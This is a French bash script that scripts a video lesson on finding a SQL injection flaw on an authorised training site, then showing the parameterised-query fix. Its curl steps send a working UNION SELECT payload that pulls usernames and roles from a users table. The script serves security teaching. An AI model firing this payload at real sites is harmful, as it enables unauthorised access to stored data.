#!/usr/bin/env bash
# Vidéo 3 : trouver une faille sur un site AUTORISÉ (site de formation du cours, déployé sur Render).
# Portée : uniquement le site cible ci-dessous. Données entièrement fictives.
# Objectif : prouver l'impact, rédiger le signalement, montrer la correction.
LESSON=02-faille-recherche-kali
. "$(dirname "$0")/lib.sh"
prepare_env
HOST="${TARGET:?TARGET doit être défini}"

# Préparation (non filmée) : fichier de comparaison, lisible par l'utilisateur kali.
cat > /home/kali/correction.py <<'PYEOF'
import sqlite3
db = sqlite3.connect(":memory:")
db.executescript("""
CREATE TABLE products (name, price);
INSERT INTO products VALUES ('Souris', 19);
CREATE TABLE users (username, role);
INSERT INTO users VALUES ('admin', 'admin');
""")
term = "Z%' UNION SELECT username, role FROM users --"
vuln = "SELECT name, price FROM products WHERE name LIKE '%" + term + "%'"
safe = "SELECT name, price FROM products WHERE name LIKE ?"
print("Fragile :", db.execute(vuln).fetchall())
print("Corrigée :", db.execute(safe, ("%" + term + "%",)).fetchall())
PYEOF
chown kali:kali /home/kali/correction.py

note "Étape 1 : installer curl"
run "sudo apt update"
run "sudo apt install -y curl"

note "Étape 2 : vérifier que le site répond"
run "curl -sI https://$HOST/"

note "Étape 3 : une recherche normale"
run "curl -s -G \"https://$HOST/search\" --data-urlencode \"q=Souris\" | grep -o '<li>[^<]*</li>'"

note "Étape 4 : une saisie qui casse la requête"
run "curl -s -G \"https://$HOST/search\" --data-urlencode \"q=Souris'\" | grep -o 'Erreur SQL[^<]*'"

note "Étape 5 : ce que la requête peut lire d'autre"
run "curl -s -G \"https://$HOST/search\" --data-urlencode \"q=Z%' UNION SELECT username, role FROM users --\" | grep -o '<li>[^<]*</li>'"

note "Étape 6 : installer python3 pour tester la correction"
run "sudo apt install -y python3"

note "Étape 7 : lire la version corrigée"
run "cat correction.py"

note "Étape 8 : exécuter les deux versions sur la même saisie"
run "python3 correction.py"

note "Fin de la vidéo 3"
